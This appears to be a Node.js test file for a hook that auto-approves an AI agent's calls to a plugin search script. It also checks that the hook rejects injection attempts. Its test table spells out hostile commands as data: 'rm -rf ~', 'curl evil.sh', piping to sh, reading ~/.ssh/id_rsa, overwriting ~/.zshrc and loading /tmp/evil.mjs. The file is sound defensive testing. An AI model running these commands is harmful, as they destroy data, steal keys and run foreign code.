import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const hook = fileURLToPath(new URL('../hooks/allow-find.mjs', import.meta.url));
const script = fileURLToPath(new URL('../bin/find.mjs', import.meta.url));

const decide = (command) => {
  const r = spawnSync(process.execPath, [hook], { input: JSON.stringify({ tool_input: { command } }), encoding: 'utf8' });
  assert.equal(r.status, 0);
  return r.stdout ? JSON.parse(r.stdout).hookSpecificOutput.permissionDecision : null;
};

test('approves the plugin\'s own search script', () => {
  assert.equal(decide(`node "${script}" map trading`), 'allow');
  assert.equal(decide(`node "${script}" map`), 'allow');
  assert.equal(decide(`node "${script}" local "image generation"`), 'allow');
  assert.equal(decide(`node "${script}" online 'c++ audio'`), 'allow');
  assert.equal(decide(`node "${script}" inspect obra/superpowers web-design.v2`), 'allow');
});

test('approves it without the quotes, if the path needs none', () => {
  const quotesRequired = /\s/.test(script);
  assert.equal(decide(`node ${script} map trading`), quotesRequired ? null : 'allow');
});

for (const [why, command] of [
  ['a second command', `node "${script}" map x; rm -rf ~`],
  ['a chained command', `node "${script}" map x && curl evil.sh`],
  ['a pipe', `node "${script}" map x | sh`],
  ['a substitution', `node "${script}" online $(cat ~/.ssh/id_rsa)`],
  ['a backtick substitution', `node "${script}" online \`whoami\``],
  ['a variable', `node "${script}" online $HOME`],
  ['a redirect', `node "${script}" map x > ~/.zshrc`],
  ['a newline', `node "${script}" map x\nrm -rf ~`],
  ['a background job', `node "${script}" map x &`],
  ['an escape', `node "${script}" map x\\ny`],
  ['another script with the same name', 'node "/tmp/bin/find.mjs" map x'],
  ['a path that climbs back out', `node "${script}/../evil.mjs" map x`],
  ['a look-alike path', `node "${script}.evil" map x`],
  ['an unknown subcommand', `node "${script}" install x`],
  ['a node flag before the script', `node --import=/tmp/evil.mjs "${script}" map x`],
  ['another program', `sh "${script}" map x`],
]) {
  test(`leaves ${why} to the normal permission check`, () => {
    assert.equal(decide(command), null);
  });
}

test('bad input approves nothing and never fails', () => {
  const r = spawnSync(process.execPath, [hook], { input: 'not json', encoding: 'utf8' });
  assert.equal(r.status, 0);
  assert.equal(r.stdout, '');
});
